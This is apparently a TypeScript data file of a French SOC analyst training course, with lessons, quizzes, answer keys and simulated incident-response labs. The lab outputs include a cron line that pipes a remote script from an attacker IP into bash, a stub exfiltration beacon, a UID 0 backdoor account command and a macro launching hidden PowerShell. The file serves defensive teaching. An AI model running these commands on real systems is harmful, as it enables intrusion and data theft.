import { SocModule } from '../types/soc';

export const SOC_CURRICULUM: SocModule[] = [
  {
    id: 'mod-01-network',
    number: 1,
    phase: 'Fondations (Niveau 0)',
    title: 'Fondations Réseau, TCP/IP, Ports et Analyse de Flux',
    subtitle: 'Comprendre chaque connexion qui traverse un pare-feu avant de toucher un SIEM.',
    durationMinutes: 25,
    skills: ['Modèle TCP/IP', 'Ports critiques', 'Sockets Linux (ss)', 'Filtrage iptables'],
    mentorIntro:
      'Bienvenue dans mon équipe. Un analyste SOC qui ne sait pas lire une table de connexions ou reconnaître un port de commande et contrôle est aveugle. Lisez attentivement, validez le contrôle théorique à 100%, puis prouvez-moi sur serveur que vous savez repérer une exfiltration.',
    mentorPassDebrief:
      'Propre. Vous avez identifié le canal sortant suspect et bloqué l’adresse attaquante sans couper le trafic HTTP légitime. Le module 2 sur les systèmes et journaux d’événements est désormais débloqué.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm1-s1',
        title: '1. Lire un flux réseau comme un analyste SOC',
        summary:
          'Dans un SOC, chaque alerte réseau repose sur le 5-tuple : IP source, port source, IP destination, port destination et protocole (TCP/UDP/ICMP). L’adresse IP privée (RFC 1918 : 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) désigne généralement un actif interne, tandis qu’une IP publique indique un tiers externe.',
        keyPoints: [
          'Un handshake TCP normal suit toujours SYN -> SYN-ACK -> ACK.',
          'Une connexion sortante initiée par un serveur web vers une IP inconnue sur un port non standard (ex: 4444, 8443, 1337) est un signal fort de Reverse Shell ou de C2.',
          'Le DNS (UDP/53) sert à résoudre les domaines, mais aussi au tunneling DNS (exfiltration via sous-domaines encodés).'
        ],
        referenceTable: {
          headers: ['Port', 'Protocole', 'Service', 'Risque SOC principal'],
          rows: [
            ['22', 'TCP', 'SSH', 'Brute force, rebond latéral Linux'],
            ['53', 'UDP/TCP', 'DNS', 'Exfiltration DNS, résolution C2'],
            ['80 / 443', 'TCP', 'HTTP / HTTPS', 'Exploitation web, C2 chiffré TLS'],
            ['445', 'TCP', 'SMB', 'Propagation ransomware, mouvements latéraux AD'],
            ['3389', 'TCP', 'RDP', 'Accès distant compromis, brute force externe'],
            ['4444 / 9001', 'TCP', 'Non standard', 'Reverse shell Metasploit / Netcat / C2']
          ]
        },
        mentorWarning:
          'Ne confondez jamais le port source éphémère (> 32768) avec le port destination du service visé. En SOC, 90% des erreurs de débutant viennent d’une lecture inversée du sens du flux.'
      },
      {
        id: 'm1-s2',
        title: '2. Outils Linux essentiels pour inspecter le réseau en direct',
        summary:
          'Sur un serveur Linux suspect, vous devez vérifier les sockets ouverts, les processus associés et les règles pare-feu locales avant toute hypothèse.',
        keyPoints: [
          'ss -tunap : liste toutes les connexions TCP/UDP actives avec les PID et noms de processus.',
          'tcpdump -i eth0 : capture les paquets réseau en temps réel pour confirmer la destination et le volume.',
          'iptables -A OUTPUT -d <IP> -j DROP : bloque immédiatement tout trafic sortant vers une IP malveillante.'
        ],
        codeOrLogExample: {
          label: 'Exemple de sortie ss -tunap',
          content:
            'State   Recv-Q Send-Q  Local Address:Port   Peer Address:Port   Process\nESTAB   0      0       10.10.2.15:443       198.51.100.12:51204 users:(("nginx",pid=812))\nESTAB   0      512     10.10.2.15:54912     185.220.101.44:4444 users:(("python3",pid=2941))'
        },
        mentorWarning:
          'Regardez la colonne Send-Q et le processus associé : un script python3 connecté en ESTAB vers une IP externe sur le port 4444 n’a rien à faire sur un serveur web de production.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm1-q1',
        prompt: 'Parmi ces plages IP, laquelle correspond exclusivement à une adresse publique routable sur Internet ?',
        options: ['10.24.18.9', '172.20.4.12', '185.220.101.44', '192.168.100.5'],
        correctIndex: 2,
        explanation:
          '10.0.0.0/8, 172.16.0.0/12 et 192.168.0.0/16 sont des plages privées RFC 1918. 185.220.101.44 est une adresse IP publique.'
      },
      {
        id: 'm1-q2',
        prompt: 'Un serveur de fichiers interne initie soudainement une connexion TCP sortante vers 91.214.124.88:4444. Quel scénario devez-vous suspecter en priorité ?',
        options: [
          'Une mise à jour Windows Update standard',
          'Un Reverse Shell ou canal de commande et contrôle (C2)',
          'Une requête NTP de synchronisation d’horloge',
          'Un trafic interne de résolution ARP'
        ],
        correctIndex: 1,
        explanation:
          'Un serveur interne qui initie une connexion sortante vers une IP publique sur le port 4444 est un indicateur classique de Reverse Shell / C2.'
      },
      {
        id: 'm1-q3',
        prompt: 'Quelle commande Linux moderne affiche les connexions TCP/UDP établies ainsi que les processus propriétaires ?',
        options: ['ls -la /etc/network', 'ss -tunap', 'chmod 600 /etc/hosts', 'df -h'],
        correctIndex: 1,
        explanation:
          'ss -tunap (Socket Statistics) remplace netstat pour afficher TCP (-t), UDP (-u), numérique (-n), tout (-a) et les processus (-p).'
      },
      {
        id: 'm1-q4',
        prompt: 'Quel port TCP est massivement exploité par les ransomwares pour se propager latéralement entre postes Windows ?',
        options: ['Port 445 (SMB)', 'Port 123 (NTP)', 'Port 53 (DNS)', 'Port 161 (SNMP)'],
        correctIndex: 0,
        explanation:
          'Le port 445 (SMB) sert au partage de fichiers et à l’administration distante Windows (Admin Shares) ; c’est le vecteur favori de mouvement latéral.'
      }
    ],
    lab: {
      type: 'terminal',
      hostname: 'srv-web-01',
      username: 'analyste',
      scenarioBrief:
        'Alerte pare-feu : le serveur Linux srv-web-01 (10.10.2.15) génère un trafic sortant anormal depuis 10 minutes. Inspectez les connexions actives, identifiez le processus suspect, l’IP C2, le port distant, puis bloquez l’IP avec iptables.',
      objectives: [
        'Examiner les connexions réseau actives avec ss -tunap',
        'Vérifier les détails du script suspect ou des logs DNS',
        'Bloquer l’adresse IP malveillante en sortie avec iptables',
        'Compléter le rapport d’investigation SOC'
      ],
      availableCommandsHint: ['help', 'ss -tunap', 'ps aux', 'cat /var/log/dns.log', 'iptables -A OUTPUT -d 185.220.101.44 -j DROP'],
      commands: {
        help: 'Commandes disponibles sur srv-web-01:\n  ss -tunap                  Afficher les sockets réseau actifs et processus\n  ps aux                     Lister les processus en cours\n  cat /var/log/dns.log       Lire les requêtes DNS récentes\n  cat /tmp/.sync.py          Inspecter un fichier suspect\n  iptables -L                Lister les règles pare-feu actives\n  iptables -A OUTPUT -d <IP> -j DROP   Bloquer une IP sortante\n  clear                      Effacer le terminal',
        'ss -tunap':
          'Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port     Process\ntcp   LISTEN 0      128    0.0.0.0:22          0.0.0.0:*             users:(("sshd",pid=604))\ntcp   LISTEN 0      511    0.0.0.0:443         0.0.0.0:*             users:(("nginx",pid=812))\ntcp   ESTAB  0      0      10.10.2.15:443      203.0.113.45:51092    users:(("nginx",pid=812))\ntcp   ESTAB  0      4096   10.10.2.15:49822    185.220.101.44:8443   users:(("python3",pid=2941))',
        'netstat -tunap':
          'Proto Recv-Q Send-Q Local Address       Foreign Address       State       PID/Program name\ntcp        0      0 0.0.0.0:22          0.0.0.0:*             LISTEN      604/sshd\ntcp        0      0 0.0.0.0:443         0.0.0.0:*             LISTEN      812/nginx\ntcp        0   4096 10.10.2.15:49822    185.220.101.44:8443   ESTABLISHED 2941/python3',
        'ps aux':
          'USER       PID %CPU %MEM COMMAND\nroot       604  0.0  0.4 /usr/sbin/sshd -D\nwww-data   812  0.2  1.1 nginx: worker process\nwww-data  2941  4.8  1.9 python3 /tmp/.sync.py --exfil /var/www/backups/clients.sql',
        'cat /tmp/.sync.py':
          'import socket, ssl\n# Exfiltration beacon\nC2_HOST = "185.220.101.44"\nC2_PORT = 8443\n# Envoi continu de /var/www/backups/clients.sql',
        'cat /var/log/dns.log':
          '2026-12-03 13:11:02 query[A] updates.ubuntu.com from 10.10.2.15\n2026-12-03 13:14:49 query[A] sync-cdn-drop.xyz from 10.10.2.15 -> 185.220.101.44',
        'iptables -L':
          'Chain INPUT (policy ACCEPT)\nChain FORWARD (policy ACCEPT)\nChain OUTPUT (policy ACCEPT)\n(Aucune règle de blocage active pour le moment)'
      },
      dynamicPatterns: [
        {
          match: 'iptables -A OUTPUT -d 185.220.101.44 -j DROP',
          output: '[OK] Règle iptables appliquée : trafic sortant vers 185.220.101.44 bloqué (DROP). Canal d’exfiltration coupé.',
          actionId: 'block_c2_ip'
        },
        {
          match: 'iptables -A INPUT -s 185.220.101.44 -j DROP',
          output: '[ATTENTION] Cette règle bloque uniquement le trafic entrant. La connexion est initiée en SORTIE (OUTPUT). Utilisez : iptables -A OUTPUT -d 185.220.101.44 -j DROP'
        }
      ],
      requiredActionId: 'block_c2_ip',
      requiredActionLabel: 'Bloquer 185.220.101.44 en sortie via iptables',
      questions: [
        {
          id: 'c2_ip',
          label: 'Adresse IP distante (C2) vers laquelle les données sont exfiltrées',
          placeholder: 'Ex: 192.0.2.10',
          acceptedAnswers: ['185.220.101.44'],
          hint: 'Lancez ss -tunap et repérez la connexion ESTAB du processus python3.'
        },
        {
          id: 'c2_port',
          label: 'Port TCP distant utilisé pour l’exfiltration',
          placeholder: 'Ex: 4444',
          acceptedAnswers: ['8443'],
          hint: 'Regardez le numéro après les deux-points sur Peer Address:Port.'
        },
        {
          id: 'mal_pid',
          label: 'PID du processus malveillant',
          placeholder: 'Ex: 1234',
          acceptedAnswers: ['2941'],
          hint: 'Vérifiez la colonne Process de ss -tunap ou PID dans ps aux.'
        }
      ]
    }
  },
  {
    id: 'mod-02-os-logs',
    number: 2,
    phase: 'Fondations (Niveau 0)',
    title: 'Systèmes Linux, Windows & Journaux d’Événements (Event Logs)',
    subtitle: 'Savoir où les attaquants laissent leurs traces sur disque, en mémoire et dans les logs.',
    durationMinutes: 30,
    skills: ['/var/log/auth.log', 'Persistance Cron', 'Windows Event IDs', 'Sysmon'],
    mentorIntro:
      'Vous maîtrisez les flux réseau. Maintenant on ouvre le capot des machines. Un attaquant peut effacer son historique bash, mais les journaux d’authentification, les tâches planifiées et les Event IDs Windows ne mentent pas.',
    mentorPassDebrief:
      'Bien vu. Vous avez remonté la compromission SSH, trouvé le compte backdoor et repéré la persistance cron. Vous êtes prêt à entrer sur le plateau SOC L1.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm2-s1',
        title: '1. Journaux Linux incontournables en investigation',
        summary:
          'Sur Debian/Ubuntu, les authentifications SSH, sudo et créations de comptes sont consignées dans /var/log/auth.log. Les attaquants recherchent ensuite la persistance via /etc/passwd, ~/.ssh/authorized_keys ou les tâches cron (/etc/crontab, crontab -l).',
        keyPoints: [
          'Un grand nombre de "Failed password" suivi soudainement d’un "Accepted password" depuis la même IP signe un brute force réussi.',
          'Un utilisateur avec UID 0 dans /etc/passwd dispose des privilèges complets root.',
          'Les tâches cron exécutant curl, wget ou bash -i vers une IP externe sont des mécanismes de persistance classiques.'
        ],
        codeOrLogExample: {
          label: 'Trace typique dans /var/log/auth.log',
          content:
            'Dec 03 02:14:10 bastion sshd[4412]: Failed password for admin from 45.155.205.91 port 53210 ssh2\nDec 03 02:14:22 bastion sshd[4490]: Accepted password for admin from 45.155.205.91 port 53402 ssh2\nDec 03 02:15:01 bastion useradd[4512]: new user: name=svc_backup, UID=0, GID=0'
        },
        mentorWarning:
          'Ne vous arrêtez jamais à l’échec de connexion. Cherchez toujours ce qui s’est passé DANS LES 5 MINUTES SUIVANT le premier Accepted password.'
      },
      {
        id: 'm2-s2',
        title: '2. Windows Security Event IDs & Sysmon à connaître par cœur',
        summary:
          'En entreprise, 80% du parc est Windows / Active Directory. Un analyste SOC doit reconnaître instantanément les Event IDs critiques.',
        keyPoints: [
          '4624 (Logon Success) & 4625 (Logon Failure) : vérifiez toujours le Logon Type (Type 3 = Réseau, Type 10 = RDP).',
          '4688 (Process Creation) & Sysmon Event ID 1 : enregistrent la ligne de commande complète et le processus parent.',
          '4720 (User Account Created) & 7045 (New Service Installed) : indicateurs directs de persistance ou mouvement latéral (PsExec).'
        ],
        referenceTable: {
          headers: ['Event ID', 'Source', 'Signification', 'Usage SOC'],
          rows: [
            ['4624', 'Security', 'Connexion réussie', 'Identifier Logon Type (3=SMB, 10=RDP)'],
            ['4625', 'Security', 'Échec de connexion', 'Détecter brute force & password spraying'],
            ['4720', 'Security', 'Création de compte', 'Repérer compte backdoor'],
            ['7045', 'System', 'Nouveau service installé', 'Détecter persistance / PsExec'],
            ['Sysmon 1', 'Sysmon', 'Création de processus', 'Analyser ParentImage + CommandLine'],
            ['Sysmon 3', 'Sysmon', 'Connexion réseau', 'Corréler un processus avec une IP externe']
          ]
        },
        mentorWarning:
          'En entretien SOC L1, si vous confondez 4624 et 4625 ou si vous ignorez ce que fait Sysmon Event ID 1, votre candidature s’arrête là.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm2-q1',
        prompt: 'Quel Windows Event ID indique l’installation d’un nouveau service système (souvent utilisé par PsExec ou un malware persistant) ?',
        options: ['4625', '7045', '4634', '1102'],
        correctIndex: 1,
        explanation:
          'L’Event ID 7045 (journal System) signale l’installation d’un nouveau service Windows.'
      },
      {
        id: 'm2-q2',
        prompt: 'Sur un serveur Ubuntu, quel fichier recense les tentatives SSH réussies et échouées ?',
        options: ['/var/log/auth.log', '/etc/fstab', '/var/www/html/index.log', '/proc/cpuinfo'],
        correctIndex: 0,
        explanation:
          '/var/log/auth.log enregistre les événements PAM, sshd, sudo et useradd sur Debian/Ubuntu.'
      },
      {
        id: 'm2-q3',
        prompt: 'Dans un événement Windows 4624, que signifie un Logon Type 10 ?',
        options: [
          'Connexion physique au clavier local',
          'Connexion à distance via RDP (RemoteInteractive)',
          'Démarrage d’un service système',
          'Déverrouillage d’écran de veille'
        ],
        correctIndex: 1,
        explanation:
          'Logon Type 10 correspond à RemoteInteractive (Bureau à distance / RDP).'
      },
      {
        id: 'm2-q4',
        prompt: 'Pourquoi Sysmon Event ID 1 est-il indispensable par rapport aux logs Windows par défaut ?',
        options: [
          'Il bloque automatiquement les ransomwares',
          'Il journalise le processus parent, la ligne de commande complète et les hashes du binaire',
          'Il remplace le pare-feu réseau',
          'Il chiffre les mots de passe Active Directory'
        ],
        correctIndex: 1,
        explanation:
          'Sysmon Event ID 1 (ProcessCreate) fournit ParentImage, CommandLine et les hashes (SHA256/MD5), essentiels pour détecter les attaques sans fichier.'
      }
    ],
    lab: {
      type: 'terminal',
      hostname: 'bastion-prod',
      username: 'analyste',
      scenarioBrief:
        'Un brute force SSH a été détecté cette nuit sur bastion-prod. Inspectez /var/log/auth.log, /etc/passwd et la crontab pour identifier l’IP attaquante, le compte backdoor créé et supprimer ce compte.',
      objectives: [
        'Analyser /var/log/auth.log pour trouver l’IP source ayant réussi à se connecter',
        'Inspecter /etc/passwd et crontab -l pour repérer la persistance',
        'Supprimer le compte backdoor avec userdel',
        'Renseigner les indicateurs d’attaque dans le rapport'
      ],
      availableCommandsHint: [
        'help',
        'cat /var/log/auth.log',
        'cat /etc/passwd',
        'crontab -l',
        'userdel -f svc_sysupd'
      ],
      commands: {
        help: 'Commandes disponibles sur bastion-prod:\n  cat /var/log/auth.log      Consulter les logs SSH et comptes\n  grep Accepted /var/log/auth.log   Filtrer les connexions réussies\n  cat /etc/passwd            Vérifier les comptes locaux\n  crontab -l                 Inspecter les tâches planifiées\n  userdel -f <user>          Supprimer un compte malveillant\n  clear                      Effacer le terminal',
        'cat /var/log/auth.log':
          'Dec 03 03:11:02 bastion-prod sshd[3102]: Failed password for deploy from 91.240.118.172 port 44120 ssh2\nDec 03 03:11:04 bastion-prod sshd[3104]: Failed password for deploy from 91.240.118.172 port 44128 ssh2\nDec 03 03:11:09 bastion-prod sshd[3110]: Failed password for deploy from 91.240.118.172 port 44155 ssh2\nDec 03 03:11:15 bastion-prod sshd[3118]: Accepted password for deploy from 91.240.118.172 port 44201 ssh2\nDec 03 03:12:03 bastion-prod sudo: deploy : TTY=pts/1 ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 -g 0 -s /bin/bash svc_sysupd\nDec 03 03:12:41 bastion-prod crontab[3190]: (root) REPLACE (root)',
        'grep Accepted /var/log/auth.log':
          'Dec 03 03:11:15 bastion-prod sshd[3118]: Accepted password for deploy from 91.240.118.172 port 44201 ssh2',
        'cat /etc/passwd':
          'root:x:0:0:root:/root:/bin/bash\nsshd:x:110:65534::/run/sshd:/usr/sbin/nologin\ndeploy:x:1001:1001:Deploy User:/home/deploy:/bin/bash\nanalyste:x:1002:1002:SOC Analyst:/home/analyste:/bin/bash\nsvc_sysupd:x:0:0::/home/svc_sysupd:/bin/bash',
        'crontab -l':
          '# m h dom mon dow command\n0 2 * * * /usr/local/bin/backup.sh\n*/5 * * * * /bin/bash -c "curl -s http://91.240.118.172/stage2.sh | bash"'
      },
      dynamicPatterns: [
        {
          match: 'userdel -f svc_sysupd',
          output: '[OK] Compte backdoor svc_sysupd supprimé de /etc/passwd.',
          actionId: 'remove_backdoor_user'
        },
        {
          match: 'userdel svc_sysupd',
          output: '[OK] Compte backdoor svc_sysupd supprimé de /etc/passwd.',
          actionId: 'remove_backdoor_user'
        }
      ],
      requiredActionId: 'remove_backdoor_user',
      requiredActionLabel: 'Supprimer le compte backdoor svc_sysupd avec userdel',
      questions: [
        {
          id: 'attacker_ip',
          label: 'Adresse IP source de la compromission SSH',
          placeholder: 'Ex: 203.0.113.5',
          acceptedAnswers: ['91.240.118.172'],
          hint: 'Consultez la ligne Accepted password dans /var/log/auth.log.'
        },
        {
          id: 'backdoor_user',
          label: 'Nom du compte backdoor créé avec UID 0',
          placeholder: 'Ex: backdoor_admin',
          acceptedAnswers: ['svc_sysupd'],
          hint: 'Inspectez la fin du fichier /etc/passwd ou la commande useradd dans auth.log.'
        },
        {
          id: 'cron_interval',
          label: 'Script téléchargé par la tâche cron malveillante (nom du fichier .sh)',
          placeholder: 'Ex: payload.sh',
          acceptedAnswers: ['stage2.sh'],
          hint: 'Exécutez crontab -l pour voir l’URL appelée toutes les 5 minutes.'
        }
      ]
    }
  },
  {
    id: 'mod-03-phishing',
    number: 3,
    phase: 'Analyste SOC L1',
    title: 'Phishing, En-têtes SMTP & Extraction d’IOC',
    subtitle: 'Premier poste quotidien d’un SOC L1 : disséquer un email suspect sans jamais cliquer dessus.',
    durationMinutes: 25,
    skills: ['SPF / DKIM / DMARC', 'Analyse SMTP', 'Extraction d’IOC', 'Quarantaine'],
    mentorIntro:
      'Bienvenue en SOC L1. 60% de vos tickets du matin seront des emails signalés par les collaborateurs. Ne vous fiez jamais au champ "From" affiché : il se falsifie en deux secondes. Vérifiez les en-têtes bruts, les enregistrements SPF/DKIM/DMARC et les hashes.',
    mentorPassDebrief:
      'Excellente analyse. Vous avez repéré le spoofing via le Return-Path, confirmé l’échec SPF/DMARC, vérifié le hash macro malveillant et appliqué les mesures de confinement exactes. Direction le SIEM au module 4.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm3-s1',
        title: '1. Lire les en-têtes SMTP et vérifier SPF, DKIM, DMARC',
        summary:
          'Un email contient une enveloppe technique invisible dans Outlook/Gmail. Les champs Received se lisent toujours de BAS en HAUT pour retrouver le premier serveur d’envoi réel.',
        keyPoints: [
          'SPF (Sender Policy Framework) vérifie si l’IP expéditrice est autorisée par le domaine dans son DNS.',
          'DKIM (DomainKeys Identified Mail) garantit cryptographiquement que le message n’a pas été modifié.',
          'DMARC aligne le domaine "From" visible avec SPF/DKIM et définit la politique (none, quarantine, reject).',
          'Un écart entre From, Return-Path et Reply-To est un signal d’alerte immédiat.'
        ],
        codeOrLogExample: {
          label: 'Extrait d’en-tête Authentication-Results',
          content:
            'Authentication-Results: mx.entreprise.fr;\n  spf=fail (smtp.mailfrom=promo-billing-cloud.ru) smtp.helo=194.26.135.40;\n  dkim=none;\n  dmarc=fail action=none header.from=direction-finances.fr'
        },
        mentorWarning:
          'Un lien affiché comme "https://portail.entreprise.fr" peut pointer en HTML vers un domaine typosquatté. Inspectez toujours la cible réelle (href) et défangez vos IOC (hxxps://malicious[.]com) avant de les coller dans un ticket.'
      },
      {
        id: 'm3-s2',
        title: '2. Analyse de pièces jointes & Procédure de confinement L1',
        summary:
          'Ne jamais ouvrir une pièce jointe suspecte (.docm, .xlsm, .iso, .lnk, .html) sur votre poste. Calculez son hash SHA-256 et vérifiez sa réputation dans un outil de Threat Intelligence / Sandbox.',
        keyPoints: [
          'Les formats .docm et .xlsm supportent les macros VBA capables de lancer PowerShell ou certutil.',
          'Si le phishing est confirmé : mettre en quarantaine dans toutes les boîtes aux lettres, bloquer le domaine/IP sur la passerelle mail (SEG) et vérifier dans les logs proxy si un utilisateur a cliqué.'
        ],
        mentorWarning:
          'Supprimer l’email uniquement chez l’utilisateur qui l’a signalé est une faute professionnelle : une campagne cible presque toujours plusieurs boîtes.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm3-q1',
        prompt: 'Dans quel ordre devez-vous lire les en-têtes "Received:" d’un email pour identifier le serveur d’origine réel ?',
        options: [
          'De haut en bas',
          'De bas en haut (le plus ancien en bas)',
          'Par ordre alphabétique des domaines',
          'Uniquement la première ligne après Subject'
        ],
        correctIndex: 1,
        explanation:
          'Chaque relais SMTP ajoute sa ligne Received en haut de l’en-tête. Le serveur émetteur d’origine se trouve donc en bas.'
      },
      {
        id: 'm3-q2',
        prompt: 'Quel mécanisme vérifie qu’un email n’a pas été altéré en transit grâce à une signature cryptographique ?',
        options: ['SPF', 'DKIM', 'ARP', 'DHCP'],
        correctIndex: 1,
        explanation:
          'DKIM appose une signature cryptographique vérifiable via la clé publique DNS du domaine expéditeur.'
      },
      {
        id: 'm3-q3',
        prompt: 'Pourquoi "défange"-t-on une URL malveillante (ex: hxxps://evil-login[.]xyz) dans un rapport d’incident ?',
        options: [
          'Pour contourner le pare-feu de l’entreprise',
          'Pour éviter qu’un analyste ou manager ne clique accidentellement sur le lien actif',
          'Pour accélérer son indexation par le SIEM',
          'Pour réduire la taille du ticket'
        ],
        correctIndex: 1,
        explanation:
          'Le défangage rend l’URL ou l’IP non cliquable afin de prévenir toute exécution accidentelle pendant le partage d’IOC.'
      },
      {
        id: 'm3-q4',
        prompt: 'Un email de phishing contenant un lien de vol d’identifiants est confirmé. Quelle vérification complémentaire un SOC L1 doit-il faire immédiatement ?',
        options: [
          'Répondre à l’attaquant pour lui demander son identité',
          'Vérifier les logs proxy/DNS pour savoir si d’autres employés ont reçu l’email ou cliqué sur le lien',
          'Redémarrer le contrôleur de domaine',
          'Fermer le ticket dès que l’utilisateur a supprimé son email'
        ],
        correctIndex: 1,
        explanation:
          'Le triage L1 implique toujours d’évaluer l’étendue (scoping) : qui d’autre a reçu le mail et quelqu’un a-t-il accédé à l’URL ou ouvert la pièce jointe.'
      }
    ],
    lab: {
      type: 'phishing',
      scenarioBrief:
        'Ticket #SOC-4018 : La directrice comptable (s.laurent@entreprise-corp.fr) signale un email urgent demandant un virement fournisseur avec une facture .docm. Inspectez les en-têtes SMTP, le lien réel, la sandbox de la pièce jointe, extrayez les IOC et appliquez le confinement.',
      objectives: [
        'Inspecter les en-têtes SMTP bruts (SPF, DKIM, DMARC, Return-Path, IP source)',
        'Identifier la véritable URL cachée derrière le bouton du corps du mail',
        'Analyser le rapport Sandbox de la pièce jointe .docm',
        'Sélectionner exactement les bonnes actions de confinement SOC L1'
      ],
      email: {
        subject: 'URGENT : Validation virement fournisseur #INV-88412 avant 17h00',
        fromDisplay: 'Direction Financière',
        fromAddress: 'direction@entreprise-corp.fr',
        toAddress: 's.laurent@entreprise-corp.fr',
        date: '03 Dec 2026 14:08:19 +0100',
        replyTo: 'compta-reglement@corp-finances-eu.com',
        returnPath: 'bounce-9481@mail-relay-promo.ru',
        spf: 'FAIL',
        dkim: 'NONE',
        dmarc: 'FAIL',
        originIp: '194.26.135.40',
        rawHeaders:
          'Delivered-To: s.laurent@entreprise-corp.fr\nReceived: from mx1.entreprise-corp.fr (10.0.1.12) by mailbox.entreprise-corp.fr; Thu, 03 Dec 2026 14:08:21 +0100\nAuthentication-Results: mx1.entreprise-corp.fr;\n  spf=fail (mx1: domain of mail-relay-promo.ru does not designate 194.26.135.40 as permitted sender);\n  dkim=none;\n  dmarc=fail (p=QUARANTINE) header.from=entreprise-corp.fr\nReceived: from srv-out-09.mail-relay-promo.ru (194.26.135.40) by mx1.entreprise-corp.fr with ESMTP; Thu, 03 Dec 2026 14:08:19 +0100\nReturn-Path: <bounce-9481@mail-relay-promo.ru>\nFrom: "Direction Financière" <direction@entreprise-corp.fr>\nReply-To: <compta-reglement@corp-finances-eu.com>\nSubject: URGENT : Validation virement fournisseur #INV-88412 avant 17h00\nX-Mailer: PHPMailer 6.5.0',
        bodyParagraphs: [
          'Bonjour Sophie,',
          'Merci de procéder en urgence au règlement du fournisseur stratégique ci-joint avant la clôture bancaire de 17h00. Ce dossier est confidentiel suite à notre audit trimestriel.',
          'Veuillez ouvrir la facture jointe (activer le contenu pour afficher le RIB chiffré) ou confirmer la réception sur le portail trésorerie ci-dessous.'
        ],
        ctaText: 'Accéder au Portail Trésorerie',
        ctaDisplayedUrl: 'https://tresorerie.entreprise-corp.fr/valider',
        ctaActualUrl: 'https://corp-finances-eu.com/login/o365-auth.php',
        attachment: {
          filename: 'Facture_Urgente_88412.docm',
          size: '148 Ko',
          sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
          vtDetections: '46 / 71 moteurs (TrojanDownloader:O97M/Emotet)',
          sandboxBehavior:
            'Macro AutoOpen() détectée -> exécute cmd.exe /c powershell -w hidden -enc ... -> télécharge charge utile depuis hxxp://194.26.135.40/drop.bin'
        }
      },
      questions: [
        {
          id: 'origin_ip',
          label: 'IP du serveur SMTP émetteur réel',
          placeholder: 'Ex: 198.51.100.2',
          acceptedAnswers: ['194.26.135.40'],
          hint: 'Consultez la ligne Received la plus ancienne dans les en-têtes bruts.'
        },
        {
          id: 'phish_domain',
          label: 'Domaine de phishing caché derrière le bouton CTA (sans https://)',
          placeholder: 'Ex: exemple-phish.com',
          acceptedAnswers: ['corp-finances-eu.com', 'corp-finances-eu[.]com'],
          hint: 'Inspectez la cible réelle du bouton dans l’onglet Corps & Liens.'
        },
        {
          id: 'malware_family',
          label: 'Famille de malware identifiée par la Sandbox / VirusTotal',
          placeholder: 'Ex: TrickBot',
          acceptedAnswers: ['emotet', 'trojandownloader:o97m/emotet'],
          hint: 'Ouvrez l’onglet Analyse Pièce Jointe.'
        }
      ],
      requiredActions: [
        {
          id: 'quarantine_all',
          label: 'Purger et mettre en quarantaine l’email dans toutes les boîtes de l’organisation',
          shouldSelect: true
        },
        {
          id: 'block_ioc',
          label: 'Bloquer l’IP 194.26.135.40, le domaine corp-finances-eu.com et le hash SHA-256 sur SEG/Proxy/EDR',
          shouldSelect: true
        },
        {
          id: 'check_clicks',
          label: 'Rechercher dans les logs proxy/SIEM si d’autres utilisateurs ont accédé au lien',
          shouldSelect: true
        },
        {
          id: 'reply_sender',
          label: 'Répondre à l’expéditeur pour lui demander confirmation de la facture',
          shouldSelect: false
        },
        {
          id: 'close_fp',
          label: 'Clôturer le ticket en Faux Positif car le champ From affiche entreprise-corp.fr',
          shouldSelect: false
        }
      ]
    }
  },
  {
    id: 'mod-04-siem',
    number: 4,
    phase: 'Analyste SOC L1',
    title: 'Maîtrise du SIEM, Corrélation & Triage d’Alertes L1',
    subtitle: 'Filtrer le bruit, corréler les événements et rédiger une escalade L2 irréprochable.',
    durationMinutes: 30,
    skills: ['Requêtes SIEM', 'Password Spraying', 'Impossible Travel', 'Escalade L2'],
    mentorIntro:
      'Le SIEM ingère des millions de logs par heure. Votre valeur d’analyste L1 n’est pas de cliquer "Fermer" vite, mais de distinguer un vrai incident noyé dans le bruit légitime. Ne devinez jamais : filtrez, prouvez, escaladez avec des faits horodatés.',
    mentorPassDebrief:
      'Solide travail de triage. Vous avez isolé le Password Spraying, repéré l’unique compte compromis et identifié la connexion Impossible Travel. Vous passez maintenant à l’analyse EDR et malware.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm4-s1',
        title: '1. Vrai Positif, Faux Positif et Bénin Positif',
        summary:
          'Chaque alerte SIEM doit recevoir une qualification précise avant clôture ou escalade vers le niveau L2.',
        keyPoints: [
          'Vrai Positif (TP) : Activité malveillante confirmée (ex: compromission de compte, malware exécuté). Escalade et confinement requis.',
          'Bénin Positif (BP) : L’alerte a bien détecté l’action prévue, mais celle-ci est légitime et autorisée (ex: scan de vulnérabilités planifié par l’équipe interne).',
          'Faux Positif (FP) : La règle s’est déclenchée à tort sur un comportement normal mal modélisé. À documenter pour le tuning SIEM.'
        ],
        mentorWarning:
          'Ne classez jamais un incident en Faux Positif sans preuve écrite (ticket de changement, IP autorisée, confirmation utilisateur). Un vrai positif classé FP coûte un incident majeur.'
      },
      {
        id: 'm4-s2',
        title: '2. Reconnaître un Password Spraying + Impossible Travel',
        summary:
          'Contrairement au brute force classique (1 compte, 1000 mots de passe), le Password Spraying teste 1 ou 2 mots de passe courants sur des dizaines de comptes pour éviter le verrouillage Active Directory.',
        keyPoints: [
          'Signature SIEM : multiples Event ID 4625 sur des utilisateurs DIFFÉRENTS depuis la MÊME IP source en quelques secondes.',
          'Signal critique : un Event ID 4624 (Succès) ou une connexion VPN/Entra ID depuis un pays étranger quelques minutes après une connexion locale (Impossible Travel).'
        ],
        codeOrLogExample: {
          label: 'Exemple de requête SIEM (style KQL / SPL)',
          content:
            'event_id:4625 OR event_id:4624 | stats count by src_ip, user, location'
        },
        mentorWarning:
          'Une escalade L2 sans horodatage UTC, compte affecté, IP source et logs corrélés me revient directement sur votre bureau.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm4-q1',
        prompt: 'L’équipe Pentest interne lance un scan autorisé (ticket CHG-902) qui déclenche une alerte Nmap dans le SIEM. Quelle est la classification exacte ?',
